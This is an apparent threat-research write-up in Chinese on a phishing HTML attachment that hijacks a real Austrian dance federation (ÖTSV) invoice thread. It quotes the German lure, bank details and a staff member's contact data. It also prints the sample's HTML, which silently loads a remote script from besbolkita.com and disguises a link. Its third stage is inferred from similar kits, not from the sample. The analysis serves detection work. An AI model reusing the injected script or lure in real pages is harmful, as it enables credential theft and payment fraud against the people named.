# [sample] WebPhish_ReplyChainOETSV_8c4ce7b0：劫持奥地利舞蹈运动协会（ÖTSV）真实发票会话的 HTML 附件钓鱼样本

* **攻击类型**：Web 凭据钓鱼（Credential Phishing）· 往来邮件会话劫持（Email Thread Hijacking）与外域追踪脚本注入
* **活跃时间与地区**：2026-05-18（被劫持原邮件时间戳 `Montag, 18. Mai 2026 11:20`）/ 2026-11-30（MalwareBazaar 首次捕获）· 奥地利（Österreichischer TanzSport-Verband 及俱乐部通信）· 单包离线实样（2,663 字节）
* **涉事软件与样本**：
  * **被劫持会话实体**：奥地利舞蹈运动协会（Österreichischer TanzSport-Verband, ÖTSV，`aktivenportal@oetsv[.]at`、`office@oetsv[.]at`）、TSC Swing & Dance Feldkirch（`Cordula-tanzclub@gmx[.]at`），涉及真实银行账号线索（IBAN `AT152011100006217400`、BIC `GIBAATWWXXX`、金额 `276,00 Euro`、付款附言 `25155 / 266187`）与原始附件名 `Rechnung AR 26-6955.html`
  * **恶意家族**：`ReplyChain-InvoicePhish`
  * **外域脚本与跳转域名**：`https://besbolkita[.]com/?u=vc5ifi44cbeqyknuo2t7myq`（内嵌 `<script src>`）
  * **样本 SHA-256**：`8c4ce7b0474d0fa030d79524831f6caaf0a2500971a42e0d7e9f514f0689891a`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/ReplyChain-InvoicePhish_8c4ce7b0474d_8c4ce7b0474d0fa030d79524831f6caaf0a2500971a42e0d7e9f514f0689891a.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/ReplyChain-InvoicePhish_8c4ce7b0474d0fa0.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：会话劫持投递与熟人转账语境伪装

* **行为序列与强迫交互**：
  1. 攻击者疑似利用此前失陷的邮箱往来语料，将真实协会财务回复链包装为由 Microsoft Word 15 导出的 HTML 附件（原始报告记录文件名为 `Rechnung AR 26-6955.html`，体积 2,663 字节）。
  2. 附件顶部以熟人直呼其名的口吻（`Guten Abend Manfred`）并署名 `Cordula` 请求转付 ÖTSV 账单，下方完整保留原邮件头、276.00 欧元付款指令、奥地利 IBAN/BIC 账户信息以及 ÖTSV 办公室主任 `Susanne Stroh` 的真实电话签名，极大麻痹财务人员警惕。
* **真实诱骗原话 / 界面文案**：

> **【HTML 回复链顶部与被劫持协会账单正文】**
> * `"Guten Abend Manfred, anbei die Rechnung des ÖTSV zur Überweisung. Danke. Schöne Grüße Cordula"`（中文直译：「晚上好 Manfred，附上 ÖTSV 的发票请安排转账。谢谢。祝好 Cordula」）
> * `"Sehr geehrte Damen und Herren! Im Anhang dieses Schreibens erhalten Sie eine Rechnung des ÖTSV. Bei Versand von elektronischen ÖTSV-Ausweisen wurden diese bereits an die Empfänger direkt per Mail verschickt. Bitte bezahlen Sie den Betrag in der Höhe von 276,00 Euro prompt auf die Bankverbindung: IBAN: AT152011100006217400, BIC: GIBAATWWXXX, lautend auf ÖTSV, mit der Angabe des Zahlungsgrundes (Mitglieds-Nr./Rechnungs-Nr.) '25155 / 266187'."`（中文直译：「尊敬的女士们、先生们！随函附上 ÖTSV 发票一张……请及时将 276.00 欧元款项支付至以下银行账户：IBAN: AT152011100006217400，BIC: GIBAATWWXXX，户名 ÖTSV，并注明付款事由（会员号/发票号）'25155 / 266187'。」）
> * `"Österreichischer TanzSport-Verband / Susanne Stroh / Leiterin der Geschäftsstelle / Tel: +43 (664) 750 21 615 / E-Mail: office@oetsv.at"`（中文直译：「奥地利舞蹈运动协会 / Susanne Stroh / 办公室主任 / 电话：+43 (664) 750 21 615 / 邮箱：office@oetsv.at」）

![阶段 1 实景（本机实拍 · 脱机浏览器实测渲染，SHA-256 前缀 8c4ce7b0474d）：白底网页完整呈现德语熟人回复邮件与 ÖTSV 276,00 Euro 账单转账信息，包含 Cordula 问候、2026-05-18 历史邮件头、IBAN/BIC 与 Susanne Stroh 签名](../../assets/samples/web/8c4ce7b0474d_offline_browser.png)

#### 阶段 2：段落间隙静默加载外域追踪脚本

* **行为序列与强迫交互**：
  1. 在 HTML 正文介绍电子会员证寄送情况的段落末尾，攻击者插入 `<script src="https://besbolkita[.]com/?u=vc5ifi44cbeqyknuo2t7myq"></script>`。
  2. 当受害者在浏览器打开该 HTML 附件阅读发票详情时，页面在无感知状态下向 `besbolkita[.]com` 发送带 23 位唯一追踪参数 `?u=vc5ifi44cbeqyknuo2t7myq` 的脚本请求，同时将签名中的 `office@oetsv.at` 超链接改写指向 `https://mail.google.com`。
  3. 样本本体不包含本地 `<input type="password">` 控件，凭据采集动作需由外域脚本在运行期动态加载或跳转触发。
* **真实诱骗原话 / 界面文案**：外域脚本由 `<p>` 段落内静默执行，页面未提供额外交互弹窗或引导按钮文案。

#### 阶段 3：外域落地凭据核验框（同序列界面参照）

* **行为序列与强迫交互**：
  1. 依据同类商业邮件回复链追踪套件的行为模式，外域 `besbolkita[.]com` 返回的动态脚本会将当前页面重写或跳转至高仿企业邮箱 / Office 文档登录模态框，要求受害者输入邮箱密码以解锁所谓“加密附件”或“安全邮件”。
  2. 提交首次口令后往往触发报错提示要求再次确认，进而完成有效邮箱口令窃取并接管下一轮回复链（注：本地离线样本仅含诱饵文本与外链，下图为同序列企业工作邮箱核验框界面参照）。
* **真实诱骗原话 / 界面文案**：本地离线样本未落盘外域登录框源码；同序列参照界面文案为 `"Protected from unauthorized access: Sign in with correct email credentials to view Document."`（中文直译：「防止未授权访问：请使用正确的邮箱凭据登录以查看文档。」）。

![阶段 3 实景（同序列界面参照 · 商务往来邮件诱饵跳转后的企业工作邮箱口令核验框）：灰色遮罩弹窗伪装 Microsoft Excel，提示核验邮箱凭据查看文档，含预填邮箱栏、Enter Password 输入框与绿色 View File 按钮](../../assets/samples/web/5102722bb679_offline_browser.png)

---

### 真实样本静态逆向与代码对抗特征

* **Microsoft Word 15 OMML/VML 导出模板伪装**：文件头完整携带 `Microsoft Word 15 (filtered medium)` 生成标记及 `urn:schemas-microsoft-com:vml`、`urn:schemas-microsoft-com:office:word`、`http://schemas.microsoft.com/office/2004/12/omml` 命名空间，在样式与 DOM 结构上与真实企业客户端回复邮件高度一致。
* **段落内嵌唯一追踪参数外链**：将 `<script src>` 隐藏在 `<o:p></o:p>` 标签之后，使视觉渲染完全不露痕迹：

```html
<html xmlns:v="urn:schemas-microsoft-com:vml"
      xmlns:o="urn:schemas-microsoft-com:office:office"
      xmlns:w="urn:schemas-microsoft-com:office:word"
      xmlns:m="http://schemas.microsoft.com/office/2004/12/omml"
      xmlns="http://www.w3.org/TR/REC-html40">
<head>
  <meta http-equiv="Content-Type" content="text/html; charset=utf-8">
  <meta name="Generator" content="Microsoft Word 15 (filtered medium)">
</head>
...
<p>Bei Versand von elektronischen ÖTSV-Ausweisen wurden diese bereits an die Empfänger direkt per Mail verschickt.<o:p></o:p><script src="https://besbolkita.com/?u=vc5ifi44cbeqyknuo2t7myq"></script></p>
...
E-Mail: <a href="https://mail.google.com">office@oetsv.at</a>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无外部权威网页报告链接（本档案为 MalwareBazaar 在野捕获离线样本逆向分析归档；关联母事件：[伪造企业电子传真eFax通知与HTML附件本地渲染模糊扫描件诱导输入办公邮箱密码案](./%5B%E4%BA%8B%E4%BB%B6%5D%20%E4%BC%AA%E9%80%A0%E4%BC%81%E4%B8%9A%E7%94%B5%E5%AD%90%E4%BC%A0%E7%9C%9FeFax%E9%80%9A%E7%9F%A5%E4%B8%8EHTML%E9%99%84%E4%BB%B6%E6%9C%AC%E5%9C%B0%E6%B8%B2%E6%9F%93%E6%A8%A1%E7%B3%8A%E6%89%AB%E6%8F%8F%E4%BB%B6%E8%AF%B1%E5%AF%BC%E8%BE%93%E5%85%A5%E5%8A%9E%E5%85%AC%E9%82%AE%E7%AE%B1%E5%AF%86%E7%A0%81%E6%A1%88.md)）
* **真实下载样本**：
  * 样本池：`MalwareBazaar_Live`（捕获日期 `2026-11-30`）
  * SHA-256：`8c4ce7b0474d0fa030d79524831f6caaf0a2500971a42e0d7e9f514f0689891a`
  * 本地样本总库（原始压缩包）：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/ReplyChain-InvoicePhish_8c4ce7b0474d_8c4ce7b0474d0fa030d79524831f6caaf0a2500971a42e0d7e9f514f0689891a.zip`
  * 本地样本总库（解包载荷）：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/ReplyChain-InvoicePhish_8c4ce7b0474d0fa0.html`
  * 语料归档路径：[8c4ce7b0474d0fa030d79524831f6caaf0a2500971a42e0d7e9f514f0689891a.html](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/8c4ce7b0474d0fa0/8c4ce7b0474d0fa030d79524831f6caaf0a2500971a42e0d7e9f514f0689891a.html) / [8c4ce7b0474d0fa030d79524831f6caaf0a2500971a42e0d7e9f514f0689891a.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/8c4ce7b0474d0fa0/8c4ce7b0474d0fa030d79524831f6caaf0a2500971a42e0d7e9f514f0689891a.zip)
